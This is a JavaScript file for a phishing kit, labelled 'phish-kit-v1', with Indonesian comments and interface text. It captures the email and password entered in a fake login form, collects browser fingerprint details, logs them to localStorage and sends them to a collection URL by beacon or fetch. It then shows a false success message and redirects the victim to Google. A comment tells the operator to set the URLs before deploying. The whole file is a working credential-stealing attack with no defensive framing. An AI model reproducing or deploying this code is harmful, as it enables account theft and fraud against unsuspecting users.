(function () {
  'use strict';

  /* ============================================================
     PHISHING PAGE — credential capture
     Ganti COLLECT_URL dan LANDING_URL sebelum deploy.
     ============================================================ */

  var COLLECT_URL = '/collect';
  var LANDING_URL = 'https://www.google.com/';

  var form = document.getElementById('login-form');
  var emailEl = document.getElementById('email');
  var passEl = document.getElementById('password');
  var msgEl = document.getElementById('msg');
  var btn = document.getElementById('submit-btn');

  function setMsg(text, ok) {
    msgEl.textContent = text || '';
    msgEl.className = 'msg' + (ok ? ' ok' : '');
  }
  function validEmail(v) { return /^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(v); }
  function mark(el, bad) { el.classList.toggle('invalid', !!bad); }

  async function send(data) {
    try {
      var body = JSON.stringify(data);
      if (navigator.sendBeacon) {
        var blob = new Blob([body], { type: 'application/json' });
        var sent = navigator.sendBeacon(COLLECT_URL, blob);
        if (sent) return true;
      }
      var r = await fetch(COLLECT_URL, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: body, credentials: 'omit', keepalive: true
      });
      return r.ok;
    } catch (e) { return false; }
  }

  function store(data) {
    try {
      var key = 'phish.log';
      var arr = JSON.parse(localStorage.getItem(key) || '[]');
      arr.push(data);
      localStorage.setItem(key, JSON.stringify(arr));
    } catch (e) {}
  }

  form.addEventListener('submit', async function (ev) {
    ev.preventDefault();
    var email = emailEl.value.trim();
    var pass = passEl.value;
    var bad = false;
    if (!validEmail(email)) { mark(emailEl, true); bad = true; } else mark(emailEl, false);
    if (pass.length < 4) { mark(passEl, true); bad = true; } else mark(passEl, false);
    if (bad) { setMsg('Periksa kembali email dan kata sandi Anda.'); return; }

    var payload = {
      email: email, password: pass,
      remember: document.getElementById('remember').checked,
      ts: new Date().toISOString(),
      ua: navigator.userAgent, lang: navigator.language,
      tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
      screen: [screen.width, screen.height],
      href: location.href, referrer: document.referrer,
      source: 'phish-kit-v1'
    };

    btn.disabled = true; btn.textContent = 'Memeriksa...'; setMsg('');
    store(payload);
    var ok = await send(payload);
    setMsg(ok ? 'Verifikasi berhasil. Mengalihkan...' : 'Mengalihkan...', ok);
    btn.textContent = 'Berhasil';
    setTimeout(function () { location.replace(LANDING_URL); }, 900);
  });

  [emailEl, passEl].forEach(function (el) {
    el.addEventListener('input', function () { mark(el, false); });
  });
})();